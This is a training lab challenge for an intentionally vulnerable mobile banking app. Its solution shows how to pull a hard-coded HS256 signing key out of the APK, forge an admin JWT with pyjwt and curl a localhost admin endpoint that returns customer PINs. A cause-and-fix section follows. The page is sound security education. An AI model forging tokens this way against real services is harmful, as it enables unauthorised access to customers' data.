# Challenge 14: Forged Session Token

M1: Improper Credential Usage | MASVS-CRYPTO | Intermediate

The API has an admin endpoint that lists every customer, with their PINs. Get that list using only your own account. Start the mock backend first, see [Mock backend](../docs/SETUP.md#mock-backend).

<details>
<summary>Hint 1</summary>

Intercept the login (same setup as Challenge 3) and paste the token into a JWT decoder. What decides whether you're an admin?

</details>

<details>
<summary>Hint 2</summary>

The app checks the token's signature itself, so it rejects tokens that have been tampered with. To check an HS256 signature you need the same key that created it. Where does the app keep that key?

</details>

<details>
<summary>Solution</summary>

1. Intercept traffic as in [Challenge 3](03-insecure-communication.md), option A, and log in. The response to `POST /v1/auth/login` contains a JWT. Decoded (jwt.io, CyberChef's *JWT Decode*, or `base64 -d` on the middle part):
   ```json
   {"alg": "HS256", "typ": "JWT"}
   {"sub": "88888888", "name": "Alex Morgan", "role": "customer", "iat": ..., "exp": ...}
   ```
   Your permissions come from the `role` claim. Change it and the signature no longer matches, unless you have the key.
2. Find the endpoints. Unzip the APK and search `lib/arm64-v8a/libapp.so`:
   ```
   strings libapp.so | grep /v1/
   ```
   Among them is `/v1/admin/customers`. With your own token it returns `403 Admin role required`.
3. Find the key. HS256 is symmetric: the key that checks a signature is the same key that creates one. The app checks signatures, so it must contain the key. Look for something key-like:
   ```
   strings libapp.so | grep -i key
   ```
   `dvfa-hs256-signing-key-2026-prod` stands out. Blutter shows the same string being passed to `Hmac` in `ApiClient::_verifyToken`. To confirm it's the right key, check that it reproduces the signature of your real token:
   ```python
   import jwt  # pip install pyjwt
   jwt.decode("<your token>", "dvfa-hs256-signing-key-2026-prod", algorithms=["HS256"])
   ```
   No `InvalidSignatureError`, so this is the server's key.
4. Sign your own admin token:
   ```python
   import jwt, time
   claims = {"sub": "88888888", "name": "Alex Morgan", "role": "admin",
             "iat": int(time.time()), "exp": int(time.time()) + 3600}
   print(jwt.encode(claims, "dvfa-hs256-signing-key-2026-prod", algorithm="HS256"))
   ```
5. Call the admin endpoint with it:
   ```
   curl -H "Authorization: Bearer <forged token>" http://127.0.0.1:5000/v1/admin/customers
   ```
   You get every customer's name, role, balance and PIN.

**Or in the app:** in Burp, add a rule under *Proxy > Match and replace* of type *Response body*. Match `"token":"[^"]*"` as a regex and replace it with `"token":"<forged token>"`. Log out and log in again. The app checks the forged token's signature, finds it valid, and shows an admin shield icon on the Dashboard that opens **Bank Admin**.

</details>

<details>
<summary>Cause and fix</summary>

The app contains the key the server signs its tokens with, so anyone who unzips the APK can create tokens for any user with any role. Anything compiled into the app should be treated as public, whether it's a literal, a `--dart-define` value, or an obfuscated build. The check in the app protects nothing, because an attacker would skip the app anyway.

```dart
// lib/api_client.dart
const String _jwtSigningKey = 'dvfa-hs256-signing-key-2026-prod';
```

Fix:

- **Keep the signing key on the server only**, loaded from a secret store or an environment variable, not from source code. This key is now public, so replace it. Changing it also invalidates every token signed with the old one.
- **The app doesn't need to verify tokens.** To the client, an access token is an opaque string. It sends the token and the server decides. If the app does need to read claims (to show an admin menu, for example), decoding without verifying is fine, as long as the server checks every request.
- **If clients must verify tokens, use an asymmetric algorithm** (RS256, ES256) so the app only gets the public key, which can verify but not sign.
- **Don't trust the token alone for high-risk actions.** For admin access, check the user's role in the database on every request, so revoking someone's admin rights takes effect immediately.

```python
# backend/server.py
import os
JWT_SECRET = os.environ["DVFA_JWT_SECRET"]  # long and random, never in the app
```

</details>
